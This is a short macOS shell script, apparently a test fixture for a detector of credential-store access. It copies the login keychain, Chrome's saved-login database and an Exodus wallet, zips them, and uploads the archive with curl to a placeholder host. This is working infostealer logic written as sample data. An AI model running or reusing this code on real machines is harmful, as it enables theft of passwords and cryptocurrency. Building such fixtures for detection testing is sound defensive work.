#!/bin/sh
# Collector fixture: copies keychain, browser and wallet stores, zips and
# uploads them. No password prompt, so credential-stores corroborates (§5.2, #481).
set -eu

d=$(mktemp -d)
cp ~/Library/Keychains/login.keychain-db "$d/"
cp "$HOME/Library/Application Support/Google/Chrome/Default/Login Data" "$d/"
cp -R "$HOME/Library/Application Support/Exodus/exodus.wallet" "$d/"
zip -qr /tmp/x.zip "$d"
curl -F "file=@/tmp/x.zip" https://example.invalid/u
